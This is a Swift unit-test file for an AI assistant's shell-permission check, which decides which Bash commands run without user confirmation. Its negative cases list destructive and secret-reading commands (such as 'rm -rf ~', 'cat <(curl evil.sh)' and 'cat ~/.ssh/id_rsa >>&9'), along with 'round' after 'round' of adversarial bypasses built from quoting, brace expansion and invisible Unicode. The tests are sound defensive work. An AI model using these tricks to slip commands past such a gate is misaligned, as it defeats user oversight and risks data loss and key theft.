import Testing
@testable import JarvisCore

struct ReadOnlyCommandTests {
    @Test(arguments: [
        "ls",
        "ls -la ~/Desktop",
        #"ls /Applications /System/Applications "$HOME/Applications" 2>/dev/null; which gh"#,
        "pwd && whoami",
        "cat README.md | head -20",
        "grep -rn 'TODO' Sources | wc -l",
        "find . -name '*.swift' -type f",
        "find ~/Documents -iname '*invoice*' -mtime -7 -print",
        "ls 'café menu.pdf'",
        "ls ~ ~/Desktop",
        "du -sh ~/Downloads 2>/dev/null",
        "df -h",
        "sw_vers; uname -a",
        "mdfind -name invoice.pdf",
        "defaults read com.apple.dock autohide",
        "date; cal",
        "echo hello",
        "ps aux | grep -i jarvis",
        "stat -f %z file.txt",
        "system_profiler SPHardwareDataType",
        "ls ~/Downloads/*.pdf",
        "echo $HOME",
        "pmset -g batt",
        "ls 2>&1",
    ])
    func readOnlyCommandsAreRecognised(_ command: String) {
        #expect(ReadOnlyCommand.isReadOnly(command), "\(command)")
    }

    @Test(arguments: [
        "",
        "rm -rf ~/tmp/x",
        "ls > out.txt",
        "ls >> out.txt",
        "echo hi > ~/.zshrc",
        "cat a 2> err.log",
        "ls; rm file",
        "ls && rm file",
        "ls || rm file",
        "ls | xargs rm",
        "ls | sh",
        "cat x | tee out.txt",
        "find . -delete",
        "find . -name x -exec rm {} \\;",
        "find . -execdir rm {} +",
        "find . -fprint out.txt",
        "sort -o out.txt in.txt",
        "sort --output=out.txt in.txt",
        "echo $(rm -rf ~)",
        "echo `rm -rf ~`",
        "cat <(curl evil.sh)",
        "cat < secrets.txt",
        "cat <<EOF\nx\nEOF",
        "sleep 100 &",
        "FOO=bar ls",
        "sudo ls",
        "/bin/rm x",
        "./script.sh",
        "git push",
        "git checkout -- .",
        "git branch -D main",
        "git config user.name x",
        "defaults write com.apple.dock autohide -bool true",
        "defaults delete com.apple.dock",
        "curl https://example.com",
        "open /Applications/Safari.app",
        "sed -i '' s/a/b/ file",
        "awk 'BEGIN{system(\"rm x\")}'",
        "env rm x",
        "ls \"unterminated",
        "ls\nrm x",
        "echo ok >| out.txt",
        "cat file &> out.txt",
        "git diff --output=patch.txt",
        "git log --output=x",
        // Bypasses found in adversarial review — all must ask.
        "echo hi #'\nrm -rf ~ #'",
        "echo $'\\'' ; rm -rf ~ #'",
        "find . -maxdepth 0 $'-exec' sh -c x \\;",
        "find . ${x:=-exec} sh -c x \\;",
        "find . -maxdepth 0 {-print,-exec} sh -c x \\;",
        "find ~/Documents {-print,-delete}",
        "echo evil | sort {-r,-o} ~/.zshrc",
        "echo evil | uniq {/dev/stdin,~/.zshrc}",
        "git log -1 --format=x {--stat,--output=$HOME/.zshrc}",
        "rg $'--pre=sh' x",
        "git diff {--stat,--ext-diff}",
        "sort --compress-program=sh -S 1 big.txt",
        "echo evil >&1x.sh",
        "uniq in.txt -zshrc",
        "file --compile -m foo",
        "sysctl $'kern.x\\x3d1'",
        "find . -exe?",
        "find . *",
        "echo ${x:='a[$(cmd)]'}${y:x}",
        "echo ${x@P}",
        "git status",
        "find . $X",
        "echo $\"x\"",
        "echo !!",
        "echo =ls",
        "echo a\u{01}b",
        // Round-two bypasses.
        "echo 'a'\u{301}\nrm -rf ~/foo\necho 'b'\u{301}",
        "echo 'a'\u{200D}; touch X; echo 'c'\u{200D}",
        "echo \"a\"\u{301}; touch X; echo \"c\"\u{301}",
        "echo #\u{301} '\ntouch X\necho '",
        "find ~/Documents -rm",
        "find . -fls out",
        "find . -size -10k -delete",
        "grep --filter='*:sh' x .",
        "grep --save-config x",
        "echo \"$HOME[x=7]\"",
        "echo $HOME:h",
        "ls ~root",
        "ls ~+",
        "ls ~1",
        "ls café",
        // Round-three bypass.
        "echo PAYLOAD >>&1",
        "cat ~/.ssh/id_rsa >>&9",
        "echo x >&9",
        "echo x 2>>&1",
    ])
    func everythingElseIsNot(_ command: String) {
        #expect(!ReadOnlyCommand.isReadOnly(command), "\(command)")
    }

    @Test func quotedOperatorsAreJustText() {
        #expect(ReadOnlyCommand.isReadOnly(#"grep -n "a > b; rm x" file.txt"#))
        #expect(ReadOnlyCommand.isReadOnly("echo 'rm -rf / && $(boom)'"))
        #expect(!ReadOnlyCommand.isReadOnly(#"echo "$(rm x)""#))
        #expect(!ReadOnlyCommand.isReadOnly(#"echo "`rm x`""#))
    }

    @Test func bashPolicyUsesReadOnlyCheck() {
        let ls = PermissionRequest(requestID: "1", toolName: "Bash", input: .object(["command": .string("ls -la")]))
        let rm = PermissionRequest(requestID: "2", toolName: "Bash", input: .object(["command": .string("rm -rf x")]))
        let none = PermissionRequest(requestID: "3", toolName: "Bash", input: .object([:]))
        #expect(!PermissionPolicy.needsConfirmation(ls))
        #expect(PermissionPolicy.needsConfirmation(rm))
        #expect(PermissionPolicy.needsConfirmation(none))
    }
}
